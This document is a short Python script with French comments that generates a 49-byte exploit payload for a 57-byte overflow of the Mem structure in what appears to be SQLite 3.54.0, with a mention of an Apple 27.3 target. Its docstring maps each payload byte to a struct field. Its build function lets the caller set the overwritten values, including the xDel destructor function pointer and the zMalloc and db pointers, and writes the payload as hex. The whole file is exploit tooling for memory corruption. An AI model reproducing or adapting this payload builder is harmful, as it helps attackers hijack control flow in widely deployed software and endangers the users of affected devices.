#!/usr/bin/env python3
"""mkpayload.py - payload 49 o (mode split : 30 o « filler » + 19 o « up »).

Meme disposition que artifacts/gen_payload.py du depot public (Mem vanilla
3.54.0, 56 o : u=0 z=8 n=16 flags=20 enc=22 eSubtype=23 db=24 szMalloc=32
uTemp=36 zMalloc=40 xDel=48 ; +0x24/0x25 = 01 26 fixes, +0x38 = 1er octet du
Mem suivant en 3.54.0 / octet 56 teste par Apple 27.3).

Le debordement de 57 o ecrit  Mem+0..56 = [6 o fixes] + filler[0:30]
+ [01 26] + up[0:19] ; donc :
  Mem.z     (+8)  <- filler[2:10]
  Mem.n     (+16) <- filler[10:14]
  Mem.flags (+20) <- filler[14:16]
  Mem.db    (+24) <- filler[18:26]
  Mem.zMalloc (+40) <- up[2:10]
  Mem.xDel  (+48) <- up[10:18]
  Mem+0x38  (+56) <- up[18]
"""
import struct


def build(z=0, n=0, flags=0, enc=0, esubtype=0, db=0, szmalloc=0,
          zmalloc=0, xdel=0, byte56=0):
    filler = bytearray(2)               # Mem+6..7
    filler += struct.pack('<Q', z & ((1 << 64) - 1))
    filler += struct.pack('<I', n & 0xffffffff)
    filler += struct.pack('<H', flags & 0xffff)
    filler += bytes([enc & 0xff, esubtype & 0xff])
    filler += struct.pack('<Q', db & ((1 << 64) - 1))
    filler += struct.pack('<I', szmalloc & 0xffffffff)
    assert len(filler) == 30
    up = bytearray(2)
    up += struct.pack('<Q', zmalloc & ((1 << 64) - 1))
    up += struct.pack('<Q', xdel & ((1 << 64) - 1))
    up += bytes([byte56 & 0xff])
    assert len(up) == 19
    return bytes(filler) + bytes(up)


if __name__ == '__main__':
    import sys
    # usage : mkpayload.py OUT.hex [z] [xdel] [db] [flags] [byte56]
    out = sys.argv[1]
    kw = {}
    names = ['z', 'xdel', 'db', 'flags', 'byte56']
    for nm, val in zip(names, sys.argv[2:]):
        kw[nm] = int(val, 0)
    p = build(**kw)
    open(out, 'w').write(p.hex() + '\n')
    print(f'wrote {out}: {len(p)} bytes {p.hex()}')
